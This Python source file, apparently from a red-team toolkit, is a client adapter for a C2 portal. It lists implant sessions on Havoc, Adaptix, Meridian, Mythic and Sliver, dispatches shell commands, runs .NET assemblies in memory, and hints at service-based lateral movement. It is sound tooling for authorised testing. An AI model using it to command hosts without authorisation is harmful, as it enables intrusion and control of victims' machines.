from __future__ import annotations

import base64
import json
import os
import time
from datetime import datetime, timezone
from typing import Any
from urllib.error import HTTPError, URLError
from urllib.parse import quote
from urllib.request import Request, urlopen

from redstrike.c2.base import BaseC2Client, key_transport_allowed
from redstrike.core.models import C2Backend, C2Session, CommandResult
from redstrike.core.runner import redact_argv

_DEFAULT_TIMEOUT = 30
_POLL_INTERVAL = 5
_FAILED_STATUSES = (
    "error", "failed", "failure", "timeout", "timed_out", "cancelled", "canceled",
)

#: Every framework C2Stack exposes through the Flight Control portal.
PORTAL_BACKENDS = (
    C2Backend.HAVOC,
    C2Backend.ADAPTIX,
    C2Backend.MERIDIAN,
    C2Backend.MYTHIC,
    C2Backend.SLIVER,
)


class PortalClient(BaseC2Client):
    """Client adapter that drives C2Stack's Flight Control portal (port 8000).

    Contract (verified live against the C2Stack v3.1.0 portal, 2026-10-04):
      * ``GET /api/ops/sessions`` -> ``{"count", "sessions": [...],
        "backends": {<name>: {"ok": bool, ...}}}``. Session entries carry
        ``{"id", "backend", "hostname", "username", "os", "pid", ...}`` and
        per-backend errors are reported in ``backends[<name>]["error"]``
        (nothing is invented for unreachable backends).
      * ``POST /api/ops/task`` with ``{"session_id", "backend", "command",
        "wait"}`` dispatches a framework-native command line:
          - havoc: catalogue vocabulary (shell/ls/ps/net/token/dotnet/...);
            unknown lines fall through to `shell`. The portal collects output
            over the ``wait`` window and returns
            ``result.output`` / ``result.errors``.
          - adaptix: AxScript (shell/powershell/bof/ls/ps/...). The portal
            only QUEUES the command; results are polled from
            ``GET /api/ops/adaptix/results?agent_id=<id>&task_id=<id>&limit=50``
            whose entries carry ``a_task_id`` / ``a_text``.
          - meridian: queued tasks are correlated through
            ``GET /api/ops/results?backend=meridian&session_id=<id>``.
          - mythic: task IDs are correlated through
            ``GET /api/ops/results?backend=mythic&session_id=<task_id>``.
          - sliver: beacon tasking (``async=true``) is correlated through
            ``GET /api/ops/sliver/tasks?beacon_id=<id>``; interactive
            sessions return collected ``result.output`` / ``result.errors``.
        Result rows are only accepted when they match the exact native task
        ID returned by the submission; unrelated or stale output is ignored.
      * Havoc in-memory .NET execution is the ``dotnet <path> [args]`` task;
        the assembly path must be readable INSIDE the portal container
        (stage it with ``docker cp <assembly> c2stack-portal-1:/tmp/``) —
        the portal reads the file and ships it base64 (AssemblyInlineExecute).
        Mythic executes assemblies via a structured ``task_command`` request
        (``task_command="execute_assembly"`` with ``assembly``/``args``).
      * The portal endpoint is unauthenticated and lab-local by design
        in a keyless local setup. Set ``C2STACK_API_KEY`` when the portal
        requires authentication; requests then carry ``X-API-Key``.

    The adapter is intentionally stdlib-only (urllib), like the mythic
    adapter, so C2 tasking adds no dependencies.
    """

    def __init__(
        self,
        backend: C2Backend = C2Backend.HAVOC,
        endpoint: str | None = None,
        timeout_seconds: int = 120,
        wait_seconds: int = 25,
    ) -> None:
        if isinstance(backend, str):
            backend = C2Backend(backend)
        if backend not in PORTAL_BACKENDS:
            raise ValueError(
                f"PortalClient drives {', '.join(b.value for b in PORTAL_BACKENDS)} "
                f"only; got {backend.value}"
            )
        self.backend = backend
        self.endpoint = (
            endpoint
            or os.environ.get("C2STACK_PORTAL_URL")
            or "http://127.0.0.1:8000"
        ).rstrip("/")
        self.api_key = os.environ.get("C2STACK_API_KEY")
        self.timeout_seconds = timeout_seconds
        self.wait_seconds = wait_seconds
        self.last_error: str | None = None

    # ------------------------------------------------------------------ HTTP
    def _get_json(self, path: str, timeout: int = _DEFAULT_TIMEOUT) -> dict[str, Any] | None:
        if self.api_key and not key_transport_allowed(self.endpoint):
            return {"ok": False, "error": "refusing to send C2STACK_API_KEY over off-host HTTP; use HTTPS"}
        headers = {"X-API-Key": self.api_key} if self.api_key else {}
        req = Request(self.endpoint + path, headers=headers, method="GET")
        try:
            with urlopen(req, timeout=timeout) as resp:
                return json.loads(resp.read().decode("utf-8", errors="replace"))
        except HTTPError as exc:
            return {"ok": False, "error": f"HTTP {exc.code}: {exc.read().decode('utf-8', errors='replace')[:200]}"}
        except (URLError, OSError, json.JSONDecodeError) as exc:
            return {"ok": False, "error": str(exc)}

    def _post_json(self, path: str, payload: dict[str, Any], timeout: int = 60) -> dict[str, Any] | None:
        if self.api_key and not key_transport_allowed(self.endpoint):
            return {"ok": False, "error": "refusing to send C2STACK_API_KEY over off-host HTTP; use HTTPS"}
        body = json.dumps(payload).encode()
        req = Request(
            self.endpoint + path,
            data=body,
            headers={
                "Content-Type": "application/json",
                **({"X-API-Key": self.api_key} if self.api_key else {}),
            },
            method="POST",
        )
        try:
            with urlopen(req, timeout=timeout) as resp:
                return json.loads(resp.read().decode("utf-8", errors="replace"))
        except HTTPError as exc:
            return {"ok": False, "error": f"HTTP {exc.code}: {exc.read().decode('utf-8', errors='replace')[:200]}"}
        except (URLError, OSError, json.JSONDecodeError) as exc:
            return {"ok": False, "error": str(exc)}

    # ------------------------------------------------------------- interface
    def list_sessions(self) -> list[C2Session]:
        data = self._get_json("/api/ops/sessions")
        if not isinstance(data, dict):
            self.last_error = "unreachable"
            return []
        if not data.get("ok", True):
            self.last_error = str(data.get("error") or "portal error")
            return []
        backend_info = (data.get("backends") or {}).get(self.backend.value)
        if isinstance(backend_info, dict) and backend_info.get("ok") is False:
            self.last_error = str(backend_info.get("error") or f"backend {self.backend.value} unavailable")
            return []
        self.last_error = None
        sessions: list[C2Session] = []
        for entry in data.get("sessions") or []:
            if entry.get("backend") != self.backend.value:
                continue
            last_seen = datetime.now(timezone.utc)
            raw_ts = entry.get("last_seen")
            if isinstance(raw_ts, (int, float)) and raw_ts > 0:
                last_seen = datetime.fromtimestamp(raw_ts, tz=timezone.utc)
            sessions.append(
                C2Session(
                    id=str(entry.get("id") or ""),
                    backend=self.backend,
                    hostname=entry.get("hostname") or "unknown",
                    username=entry.get("username") or "unknown",
                    os=entry.get("os") or "windows",
                    transport=entry.get("listener") or entry.get("transport") or "http",
                    last_seen=last_seen,
                    is_alive=bool(entry.get("is_alive", True)),
                    remote_address=entry.get("internal_ip") or entry.get("remote"),
                )
            )
        return sessions

    def shell(
        self,
        session_id: str,
        command: str,
        timeout_seconds: int = 60,
    ) -> CommandResult:
        display_cmd = [f"c2stack-portal:{self.backend.value}", "task", session_id, command]
        started = time.monotonic()
        if self.backend == C2Backend.ADAPTIX:
            return self._shell_adaptix(session_id, command, timeout_seconds, display_cmd, started)
        payload = {
            "session_id": session_id,
            "backend": self.backend.value,
            "command": command,
            "wait": min(timeout_seconds, max(self.wait_seconds, 5)),
        }
        data = self._post_json("/api/ops/task", payload, timeout=payload["wait"] + 60)
        if not isinstance(data, dict):
            return CommandResult(
                command=redact_argv(display_cmd),
                return_code=1,
                stdout="",
                stderr="portal /api/ops/task returned no JSON",
                duration_seconds=time.monotonic() - started,
            )
        if data.get("ok") is False or data.get("error"):
            return CommandResult(
                command=redact_argv(display_cmd),
                return_code=1,
                stdout="",
                stderr=str(data.get("error") or "portal task failed"),
                duration_seconds=time.monotonic() - started,
            )
        result = data.get("result")
        if not isinstance(result, dict):
            result = {}
        if self.backend == C2Backend.MERIDIAN:
            task_id = str(data.get("task_id") or result.get("queued") or "")
            if task_id:
                return self._poll_meridian(session_id, task_id, timeout_seconds, display_cmd, started)
        elif self.backend == C2Backend.MYTHIC:
            task_id = str(data.get("task_id") or result.get("id") or "")
            if task_id:
                return self._poll_mythic(task_id, timeout_seconds, display_cmd, started)
        elif self.backend == C2Backend.SLIVER:
            task_id = str(data.get("task_id") or result.get("queued") or "")
            is_async = data.get("async") is True or result.get("async") is True
            if is_async and task_id:
                return self._poll_sliver(session_id, task_id, timeout_seconds, display_cmd, started)
        output = str(result.get("output") or "")
        errors = str(result.get("errors") or "")
        return CommandResult(
            command=redact_argv(display_cmd),
            return_code=1 if errors else 0,
            stdout=output,
            stderr=errors,
            duration_seconds=time.monotonic() - started,
        )

    # ------------------------------------------------------------ poll helpers
    @classmethod
    def _rows_from(cls, data: Any, *keys: str) -> list[dict[str, Any]]:
        if isinstance(data, list):
            return [row for row in data if isinstance(row, dict)]
        if not isinstance(data, dict):
            return []
        for key in keys:
            rows = data.get(key)
            if isinstance(rows, list):
                return [row for row in rows if isinstance(row, dict)]
        for key in ("result", "row", "task"):
            row = data.get(key)
            if isinstance(row, dict):
                return [row]
        if any(
            key in data
            for key in (
                "task_id", "id", "status", "state", "completed",
                "stdout", "stderr", "output", "errors",
            )
        ):
            return [data]
        return []

    @staticmethod
    def _result_rows(data: Any) -> list[dict[str, Any]]:
        return PortalClient._rows_from(data, "results", "tasks", "rows", "items")

    @staticmethod
    def _text(row: dict[str, Any], *keys: str) -> str:
        for key in keys:
            value = row.get(key)
            if value is None:
                continue
            if isinstance(value, list):
                text = "\n".join(str(item) for item in value if item is not None)
            elif isinstance(value, dict):
                text = json.dumps(value)
            else:
                text = str(value)
            if text:
                return text
        return ""

    @classmethod
    def _output_text(cls, row: dict[str, Any], *keys: str) -> str:
        for key in keys:
            if row.get(key) not in (None, ""):
                return cls._text(row, key)
            encoded = row.get(f"{key}_b64")
            if encoded:
                try:
                    return base64.b64decode(str(encoded)).decode("utf-8", errors="replace")
                except (ValueError, TypeError):
                    continue
        return ""

    @staticmethod
    def _exit_code(raw: Any, default: int) -> int:
        if raw is None or raw == "":
            return default
        try:
            return int(raw)
        except (TypeError, ValueError):
            return default

    @staticmethod
    def _terminal_status(status: str) -> bool:
        return status in ("complete", "completed", "success", "done") or status in _FAILED_STATUSES

    @staticmethod
    def _timeout_result(
        display_cmd: list[str], message: str, started: float
    ) -> CommandResult:
        return CommandResult(
            command=redact_argv(display_cmd),
            return_code=124,
            stdout="",
            stderr=message,
            duration_seconds=time.monotonic() - started,
            timed_out=True,
        )

    def _poll_meridian(
        self,
        session_id: str,
        task_id: str,
        timeout_seconds: int,
        display_cmd: list[str],
        started: float,
    ) -> CommandResult:
        query = f"backend=meridian&session_id={quote(str(session_id), safe='')}"
        deadline = started + timeout_seconds
        while time.monotonic() < deadline:
            data = self._get_json(f"/api/ops/results?{query}")
            for row in self._result_rows(data):
                if str(row.get("task_id") or "") != task_id:
                    continue
                status = str(row.get("status") or "").lower()
                if status in ("queued", "pending", "running", "in_progress", "started"):
                    continue
                rc = 1 if status == "error" else self._exit_code(row.get("exit_code"), 0)
                self.last_error = None
                return CommandResult(
                    command=redact_argv(display_cmd),
                    return_code=rc,
                    stdout=self._output_text(row, "stdout"),
                    stderr=self._output_text(row, "stderr"),
                    duration_seconds=time.monotonic() - started,
                )
            time.sleep(_POLL_INTERVAL)
        message = f"no meridian result for task {task_id} within {timeout_seconds}s (beacon interval)"
        self.last_error = message
        return self._timeout_result(display_cmd, message, started)

    def _poll_mythic(
        self,
        task_id: str,
        timeout_seconds: int,
        display_cmd: list[str],
        started: float,
    ) -> CommandResult:
        query = f"backend=mythic&session_id={quote(str(task_id), safe='')}"
        deadline = started + timeout_seconds
        while time.monotonic() < deadline:
            data = self._get_json(f"/api/ops/results?{query}")
            if isinstance(data, dict) and isinstance(data.get("results"), list):
                raw_results = data["results"]
                if raw_results and all(isinstance(item, str) for item in raw_results):
                    texts = [item for item in raw_results if item]
                    if texts:
                        self.last_error = None
                        return CommandResult(
                            command=redact_argv(display_cmd),
                            return_code=0,
                            stdout="\n".join(texts),
                            stderr="",
                            duration_seconds=time.monotonic() - started,
                        )
            for row in self._result_rows(data):
                row_id = str(row.get("task_id") or row.get("id") or "")
                if row_id and row_id != task_id:
                    continue
                status = str(row.get("status") or "").lower()
                completed = (
                    row.get("completed") is True
                    or str(row.get("completed")).lower() in ("true", "t")
                )
                stdout = self._output_text(row, "stdout", "output", "response", "responses")
                if not completed and not self._terminal_status(status) and not stdout:
                    continue
                stderr = self._output_text(row, "stderr", "error")
                if row.get("exit_code") not in (None, ""):
                    rc = self._exit_code(row.get("exit_code"), 0)
                else:
                    failed = (
                        status in _FAILED_STATUSES
                        or str(row.get("is_error")).lower() in ("true", "t")
                        or str(row.get("has_error")).lower() in ("true", "t")
                    )
                    rc = 1 if failed else 0
                self.last_error = None
                return CommandResult(
                    command=redact_argv(display_cmd),
                    return_code=rc,
                    stdout=stdout,
                    stderr=stderr,
                    duration_seconds=time.monotonic() - started,
                )
            time.sleep(_POLL_INTERVAL)
        message = f"no mythic result for task {task_id} within {timeout_seconds}s (beacon interval)"
        self.last_error = message
        return self._timeout_result(display_cmd, message, started)

    def _poll_sliver(
        self,
        session_id: str,
        task_id: str,
        timeout_seconds: int,
        display_cmd: list[str],
        started: float,
    ) -> CommandResult:
        query = f"beacon_id={quote(str(session_id), safe='')}"
        deadline = started + timeout_seconds
        while time.monotonic() < deadline:
            data = self._get_json(f"/api/ops/sliver/tasks?{query}")
            for row in self._result_rows(data):
                row_id = str(row.get("task_id") or row.get("id") or "")
                if row_id != task_id:
                    continue
                status = str(row.get("status") or row.get("state") or "").lower()
                completed = (
                    row.get("completed") is True
                    or str(row.get("completed")).lower() in ("true", "t")
                )
                failed = (
                    row.get("failed") is True
                    or str(row.get("failed")).lower() in ("true", "t")
                )
                if status in ("queued", "pending", "running", "in_progress", "started"):
                    continue
                stdout = self._output_text(row, "output", "stdout", "response")
                stderr = self._output_text(row, "errors", "stderr", "error")
                if not (
                    self._terminal_status(status)
                    or completed
                    or failed
                    or stdout
                    or stderr
                ):
                    continue
                if row.get("exit_code") not in (None, ""):
                    rc = self._exit_code(row.get("exit_code"), 0)
                else:
                    rc = 1 if (
                        failed
                        or status in _FAILED_STATUSES
                        or bool(stderr)
                    ) else 0
                self.last_error = None
                return CommandResult(
                    command=redact_argv(display_cmd),
                    return_code=rc,
                    stdout=stdout,
                    stderr=stderr,
                    duration_seconds=time.monotonic() - started,
                )
            time.sleep(_POLL_INTERVAL)
        message = (
            f"no completed sliver task {task_id} for beacon {session_id} "
            f"within {timeout_seconds}s (beacon interval)"
        )
        self.last_error = message
        return self._timeout_result(display_cmd, message, started)

    def _shell_adaptix(
        self,
        session_id: str,
        command: str,
        timeout_seconds: int,
        display_cmd: list[str],
        started: float,
    ) -> CommandResult:
        """Adaptix queues AxScript commands; output lands in the task list."""
        data = self._post_json(
            "/api/ops/task",
            {"session_id": session_id, "backend": "adaptix", "command": command},
        )
        if not isinstance(data, dict):
            return CommandResult(
                command=redact_argv(display_cmd),
                return_code=1,
                stdout="",
                stderr="portal /api/ops/task returned no JSON",
                duration_seconds=time.monotonic() - started,
            )
        if data.get("ok") is False or data.get("error"):
            return CommandResult(
                command=redact_argv(display_cmd),
                return_code=1,
                stdout="",
                stderr=str(data.get("error") or "portal task failed"),
                duration_seconds=time.monotonic() - started,
            )

        expected_task_id = str(data.get("task_id") or (data.get("result") or {}).get("task_id") or "")
        if not expected_task_id:
            return CommandResult(
                command=redact_argv(display_cmd),
                return_code=2,
                stdout="",
                stderr="portal did not return an Adaptix task ID; refusing to attribute unrelated task output",
                duration_seconds=time.monotonic() - started,
            )
        deadline = started + timeout_seconds
        while time.monotonic() < deadline:
            for task in self._adaptix_tasks(session_id, expected_task_id):
                if str(task.get("a_task_id") or "") != expected_task_id:
                    continue
                status = str(task.get("a_status") or "").lower()
                if status in ("queued", "pending", "running"):
                    continue
                if task.get("a_completed") is not True and status not in ("complete", "completed", "failed", "error"):
                    continue
                out = str(task.get("a_text") or task.get("a_message") or "")
                err = str(task.get("a_error") or "")
                rc = 1 if (err or status in ("failed", "error")) else 0
                self.last_error = None
                return CommandResult(
                    command=redact_argv(display_cmd),
                    return_code=rc,
                    stdout=out,
                    stderr=err,
                    duration_seconds=time.monotonic() - started,
                )
            time.sleep(_POLL_INTERVAL)
        message = f"no completed adaptix task for {session_id} within {timeout_seconds}s (beacon interval)"
        self.last_error = message
        return self._timeout_result(display_cmd, message, started)

    def _adaptix_tasks(
        self, agent_id: str, task_id: str | None = None
    ) -> list[dict[str, Any]]:
        params = [f"agent_id={quote(str(agent_id), safe='')}"]
        if task_id:
            params.append(f"task_id={quote(str(task_id), safe='')}")
        params.append("limit=50")
        data = self._get_json(f"/api/ops/adaptix/results?{'&'.join(params)}")
        if isinstance(data, dict) and isinstance(data.get("tasks"), list):
            return [task for task in data["tasks"] if isinstance(task, dict)]
        return self._rows_from(data, "tasks", "results", "rows")

    def execute_assembly(
        self,
        session_id: str,
        assembly: str,
        args: list[str] | None = None,
        timeout_seconds: int = 120,
    ) -> CommandResult:
        display_cmd = [
            f"c2stack-portal:{self.backend.value}", "execute-assembly",
            session_id, assembly,
        ] + (args or [])
        if self.backend == C2Backend.ADAPTIX:
            return CommandResult(
                command=redact_argv(display_cmd),
                return_code=2,
                stdout="",
                stderr=(
                    "adaptix AxScript has no .NET assembly loader (catalogue: shell/"
                    "powershell/bof/...). Use the havoc backend (dotnet), the mythic "
                    "backend (execute_assembly), or an adaptix `bof` task."
                ),
                duration_seconds=0.0,
            )
        if self.backend == C2Backend.MERIDIAN:
            return CommandResult(
                command=redact_argv(display_cmd),
                return_code=2,
                stdout="",
                stderr=(
                    "meridian backend has no execute-assembly module through the "
                    "portal (built-in modules are exec/download/upload/sleep/exit). "
                    "Use builtin/exec or a different backend."
                ),
                duration_seconds=0.0,
            )
        if self.backend == C2Backend.SLIVER:
            return CommandResult(
                command=redact_argv(display_cmd),
                return_code=2,
                stdout="",
                stderr=(
                    "sliver portal tasking has no execute-assembly command through "
                    "the portal; use the dedicated SliverClient adapter or a "
                    "different backend."
                ),
                duration_seconds=0.0,
            )
        if not assembly:
            return CommandResult(
                command=redact_argv(display_cmd),
                return_code=2,
                stdout="",
                stderr="no assembly path provided",
                duration_seconds=0.0,
            )
        if self.backend == C2Backend.MYTHIC:
            started = time.monotonic()
            wait = min(timeout_seconds, max(self.wait_seconds, 5))
            payload = {
                "session_id": session_id,
                "backend": "mythic",
                "command": "execute_assembly",
                "task_command": "execute_assembly",
                "params": {"assembly": assembly, "args": list(args or [])},
                "wait": wait,
            }
            data = self._post_json("/api/ops/task", payload, timeout=wait + 60)
            if not isinstance(data, dict):
                return CommandResult(
                    command=redact_argv(display_cmd),
                    return_code=1,
                    stdout="",
                    stderr="portal /api/ops/task returned no JSON",
                    duration_seconds=time.monotonic() - started,
                )
            if data.get("ok") is False or data.get("error"):
                return CommandResult(
                    command=redact_argv(display_cmd),
                    return_code=1,
                    stdout="",
                    stderr=str(data.get("error") or "portal task failed"),
                    duration_seconds=time.monotonic() - started,
                )
            result = data.get("result")
            if not isinstance(result, dict):
                result = {}
            task_id = str(data.get("task_id") or result.get("id") or "")
            if not task_id:
                return CommandResult(
                    command=redact_argv(display_cmd),
                    return_code=2,
                    stdout="",
                    stderr=(
                        "portal did not return a Mythic task ID; refusing to "
                        "attribute unrelated task output"
                    ),
                    duration_seconds=time.monotonic() - started,
                )
            return self._poll_mythic(task_id, timeout_seconds, display_cmd, started)
        cmdline = " ".join(["dotnet", assembly] + (args or []))
        return self.shell(session_id, cmdline, timeout_seconds)

    def psexec(
        self,
        session_id: str,
        target: str,
        service_name: str,
        bin_path: str,
        timeout_seconds: int = 120,
    ) -> CommandResult:
        display_cmd = [
            f"c2stack-portal:{self.backend.value}", "psexec",
            session_id, target, service_name,
        ]
        return CommandResult(
            command=redact_argv(display_cmd),
            return_code=2,
            stdout="",
            stderr=(
                f"{self.backend.value} has no psexec task through the portal; queue "
                "framework-native lateral movement via shell() instead (e.g. "
                "`shell sc \\\\target create ...` or a WMI launch)."
            ),
            duration_seconds=0.0,
        )

    # ---------------------------------------------------------------- extras
    def catalogue(self) -> dict[str, Any] | None:
        """Per-framework tasking vocabulary from the portal (OPSEC-safe lookup)."""
        data = self._get_json("/api/ops/catalogues")
        if not isinstance(data, dict):
            return None
        return data.get(self.backend.value)
